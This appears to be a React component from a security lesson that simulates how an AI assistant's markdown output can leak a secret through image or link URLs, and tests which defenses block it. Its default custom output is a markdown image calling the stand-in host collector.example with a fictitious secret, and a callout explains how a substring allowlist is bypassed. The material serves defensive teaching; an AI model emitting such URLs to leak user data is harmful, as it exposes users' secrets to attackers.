import { useMemo, useState, type CSSProperties } from 'react';
import { Widget, Segmented, Readout, Callout } from '@/widgets/kit';
import { ALLOWED, SECRET, leaked, parseUrl, requestsMade, type DefenseId } from './lib';
import { DEFENSES, samples } from './labels.english';

/**
 * Banco de pruebas de canales de exfiltración (inocuo: dominio .example reservado y secreto ficticio).
 * Pregunta: ¿qué peticiones de red provoca una salida del asistente y qué defensa las corta de verdad?
 * El lector elige una salida o escribe la suya, aplica una defensa y ve las peticiones resultantes con una marca
 * cuando el secreto viaja en la URL. La tabla inferior cuenta, para cada defensa, cuántas de las siete salidas
 * maliciosas siguen filtrando el secreto sin clic (imágenes) o con clic (enlaces).
 * Datos: plantillas generadas por la misma celda de Pyodide de la lección; no son mediciones.
 */

const CUSTOM = 'custom';
type Leak = 'zero' | 'click' | 'safe' | 'lost';
const SHORT: Record<DefenseId, string> = { none: "None", noimg: "No images", naive: "Naive", host: "By host" };
const LEAK_BG: Record<Leak, string> = {
  zero: 'color-mix(in srgb, var(--viz-8) 30%, transparent)',
  click: 'color-mix(in srgb, var(--viz-4) 30%, transparent)',
  safe: 'color-mix(in srgb, var(--viz-3) 14%, transparent)',
  lost: 'color-mix(in srgb, var(--ink-3) 18%, transparent)',
};
const LEAK_TXT: Record<Leak, string> = { zero: "without click", click: "with click", safe: "no leak", lost: "lost" };

function Row({ r, sel, defense, onPick }: { r: { id: string; name: string; cells: Leak[] }; sel: boolean; defense: DefenseId; onPick: (id: string, d: DefenseId) => void }) {
  return (
    <>
      <button type="button" onClick={() => onPick(r.id, defense)} style={{ minWidth: 0, textAlign: 'left', border: 'none', background: sel ? 'color-mix(in srgb, var(--viz-1) 18%, transparent)' : 'transparent', color: 'var(--ink)', fontWeight: sel ? 600 : 400, fontSize: '0.76rem', padding: '0.2rem 0.3rem', borderRadius: 4, cursor: 'pointer', overflowWrap: 'anywhere' }}>{r.name}</button>
      {r.cells.map((c, j) => {
        const d = DEFENSES[j].id;
        const on = sel && d === defense;
        return (
          <button key={d} type="button" aria-label={`${r.name}, ${DEFENSES[j].label}: ${LEAK_TXT[c]}`} onClick={() => onPick(r.id, d)} style={{ minWidth: 0, border: on ? '2px solid var(--ink)' : '1px solid var(--line)', background: LEAK_BG[c], color: 'var(--ink)', borderRadius: 4, fontSize: '0.68rem', padding: '0.15rem 0.1rem', cursor: 'pointer', lineHeight: 1.2 }}>
            {LEAK_TXT[c]}
          </button>
        );
      })}
    </>
  );
}

export default function ExfilSandbox() {
  const all = useMemo(() => samples(), []);
  const [sel, setSel] = useState<string>('img-query');
  const [defense, setDefense] = useState<DefenseId>('none');
  const [custom, setCustom] = useState('See: ![x](https://collector.example/p?d=COBRE-731)');

  const fn = DEFENSES.find((d) => d.id === defense)!.fn;
  const md = sel === CUSTOM ? custom : all.find((s) => s.id === sel)!.md;
  const after = fn(md);
  const before = requestsMade(md);
  const reqs = requestsMade(after);

  /* matriz: para cada salida y cada defensa, ¿qué canal sigue sacando el secreto? */
  const matrix = useMemo(() => {
    const bad = all.filter((s) => requestsMade(s.md).some((r) => leaked(r.url)));
    const cell = (md: string, fn: (m: string) => string): Leak => {
      const rs = requestsMade(fn(md)).filter((r) => leaked(r.url));
      if (rs.some((r) => r.kind === 'imagen')) return 'zero';
      if (rs.some((r) => r.kind === 'enlace')) return 'click';
      // una salida legítima cuya petición desaparece: la defensa cuesta utilidad
      return requestsMade(md).length > requestsMade(fn(md)).length && !requestsMade(md).some((r) => leaked(r.url)) ? 'lost' : 'safe';
    };
    return {
      total: bad.length,
      rows: all.map((s) => ({ id: s.id, name: s.name, cells: DEFENSES.map((d) => cell(s.md, d.fn)) })),
      zero: DEFENSES.map((d) => bad.filter((s) => cell(s.md, d.fn) === 'zero').length),
      click: DEFENSES.map((d) => bad.filter((s) => cell(s.md, d.fn) === 'click').length),
    };
  }, [all]);

  const leakZero = reqs.filter((r) => r.kind === 'imagen' && leaked(r.url)).length;
  const leakClick = reqs.filter((r) => r.kind === 'enlace' && leaked(r.url)).length;

  const reset = () => {
    setSel('img-query');
    setDefense('none');
  };

  const box: CSSProperties = {
    border: '1px solid var(--line)',
    borderRadius: 'var(--r-md)',
    background: 'var(--viz-surface)',
    padding: '0.6rem 0.75rem',
    minWidth: 0,
  };
  const code: CSSProperties = {
    fontFamily: 'var(--font-mono)',
    fontSize: '0.78rem',
    lineHeight: 1.5,
    color: 'var(--ink)',
    whiteSpace: 'pre-wrap',
    overflowWrap: 'anywhere',
    margin: 0,
  };
  const cap: CSSProperties = { fontSize: '0.72rem', color: 'var(--ink-2)', textTransform: 'uppercase', letterSpacing: '0.04em', marginBottom: '0.3rem' };

  return (
    <Widget locale="en"
      layout="bottom"
      onReset={reset}
      hint="Click a cell of the matrix to see that output with that defense. Images trigger requests when rendered; links do so only when clicked. Test the two allowlists with the outputs 'host allowed as parameter' and 'domain allowed as prefix'."
      controls={
        <>
          <Segmented
            label="Defense"
            value={defense}
            onChange={setDefense}
            options={DEFENSES.map((d) => ({ value: d.id, label: d.label }))}
          />
        </>
      }
      readouts={
        <>
          <Readout label="Requests before" value={String(before.length)} />
          <Readout label="Requests after" value={String(reqs.length)} />
          <Readout label="Leaks without click" value={String(leakZero)} emphasis={leakZero > 0} color={leakZero > 0 ? 'var(--viz-8)' : undefined} />
          <Readout label="Leaks with click" value={String(leakClick)} emphasis={leakClick > 0} color={leakClick > 0 ? 'var(--viz-8)' : undefined} />
        </>
      }
    >
      <div style={{ display: 'grid', gap: '0.75rem', padding: '0.75rem', color: 'var(--ink)' }}>
        <div style={box}>
          <div style={cap}>Each output with each defense: Does the secret leak? (click a cell)</div>
          <div role="table" style={{ display: 'grid', gridTemplateColumns: 'minmax(0, 1.6fr) repeat(4, minmax(0, 1fr))', gap: 3, fontSize: '0.76rem', alignItems: 'stretch' }}>
            <div role="columnheader" />
            {DEFENSES.map((d) => (
              <button key={d.id} type="button" onClick={() => setDefense(d.id)} style={{ minWidth: 0, border: 'none', background: d.id === defense ? 'color-mix(in srgb, var(--viz-1) 18%, transparent)' : 'transparent', color: 'var(--ink)', fontWeight: 600, fontSize: '0.7rem', padding: '0.2rem 0.1rem', borderRadius: 4, cursor: 'pointer', overflowWrap: 'normal', lineHeight: 1.2 }}>{SHORT[d.id]}</button>
            ))}
            {matrix.rows.map((r) => (
              <Row key={r.id} r={r} sel={sel === r.id} defense={defense} onPick={(id, d) => { setSel(id); setDefense(d); }} />
            ))}
            <div style={{ fontWeight: 600, padding: '0.2rem 0.3rem', borderTop: '1px solid var(--line)' }}>Leaking, out of {matrix.total}</div>
            {DEFENSES.map((d, j) => (
              <div key={d.id} style={{ textAlign: 'center', padding: '0.2rem 0.1rem', borderTop: '1px solid var(--line)', fontVariantNumeric: 'tabular-nums' }}>
                {matrix.zero[j]} + {matrix.click[j]}
              </div>
            ))}
          </div>
          <div style={{ display: 'flex', flexWrap: 'wrap', gap: '0.3rem 0.9rem', marginTop: '0.45rem', fontSize: '0.74rem', color: 'var(--ink-2)', alignItems: 'center' }}>
            {(['zero', 'click', 'safe', 'lost'] as Leak[]).map((k) => (
              <span key={k} style={{ display: 'inline-flex', gap: 4, alignItems: 'center' }}>
                <span style={{ width: 12, height: 12, borderRadius: 3, background: LEAK_BG[k], border: '1px solid var(--line)' }} />
                {k === 'zero' ? "leaks without click (image)" : k === 'click' ? "leaks when clicked (link)" : k === 'safe' ? "no leak" : "the legitimate image is lost"}
              </span>
            ))}
            <span>Row of totals: without click + with click.</span>
            <button type="button" onClick={() => setSel(CUSTOM)} style={{ border: '1px solid var(--line-strong)', background: sel === CUSTOM ? 'color-mix(in srgb, var(--viz-1) 18%, transparent)' : 'var(--viz-surface)', color: 'var(--ink)', borderRadius: 4, padding: '0.1rem 0.45rem', cursor: 'pointer', fontSize: '0.74rem' }}>Write mine</button>
          </div>
        </div>

        <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(min(100%, 16rem), 1fr))', gap: '0.75rem' }}>
          <div style={box}>
            <div style={cap}>Text that the assistant produces</div>
            {sel === CUSTOM ? (
              <textarea
                value={custom}
                onChange={(e) => setCustom(e.target.value)}
                rows={4}
                aria-label="Custom output"
                style={{ ...code, width: '100%', background: 'transparent', border: '1px solid var(--line)', borderRadius: 'var(--r-sm)', padding: '0.3rem', resize: 'vertical' }}
              />
            ) : (
              <pre style={code}>{md}</pre>
            )}
          </div>
          <div style={box}>
            <div style={cap}>What arrives at the browser after the defense</div>
            <pre style={code}>{after || '(empty)'}</pre>
          </div>
        </div>

        <div style={box}>
          <div style={cap}>Triggered network requests</div>
          {reqs.length === 0 ? (
            <div style={{ fontSize: '0.85rem', color: 'var(--ink-2)' }}>None: there is nothing that the browser requests.</div>
          ) : (
            <ul style={{ listStyle: 'none', margin: 0, padding: 0, display: 'grid', gap: '0.35rem' }}>
              {reqs.map((r, i) => {
                const p = parseUrl(r.url);
                const lk = leaked(r.url);
                const allowed = ALLOWED.includes(p.host);
                return (
                  <li key={i} style={{ display: 'flex', flexWrap: 'wrap', gap: '0.4rem', alignItems: 'baseline', fontSize: '0.82rem' }}>
                    <span style={{ fontWeight: 600 }}>{r.kind === 'imagen' ? "Image (automatic)" : "Link (click)"}</span>
                    <code style={{ fontFamily: 'var(--font-mono)', fontSize: '0.76rem', overflowWrap: 'anywhere', minWidth: 0 }}>{r.url}</code>
                    <span style={{ color: 'var(--ink-2)' }}>host: {p.host || '(same origin)'}{allowed ? " (allowed)" : ''}</span>
                    {lk && (
                      <span style={{ color: 'var(--ink)', background: 'color-mix(in srgb, var(--viz-8) 22%, transparent)', borderRadius: 4, padding: '0 0.35rem', fontWeight: 600 }}>
                        the secret {SECRET} travels in the URL
                      </span>
                    )}
                  </li>
                );
              })}
            </ul>
          )}
        </div>

        {defense === 'naive' && (
          <Callout tone="warn">The substring «docs.example» appears in the URL even though the host is another. Whoever checks with <code>in</code> instead of parsing the URL admits <code>collector.example</code>.</Callout>
        )}
        {defense === 'noimg' && (
          <Callout tone="info">Without remote images, the clickless channel is closed, but a link with the secret still remains: someone needs to click it.</Callout>
        )}
        {defense === 'host' && (
          <Callout tone="good">After the host was analyzed and compared exactly, none of the {matrix.total} malicious outputs leak the secret. The channel that is not for rendering (tools, emails) still exists: this defense does not see it.</Callout>
        )}
      </div>
    </Widget>
  );
}
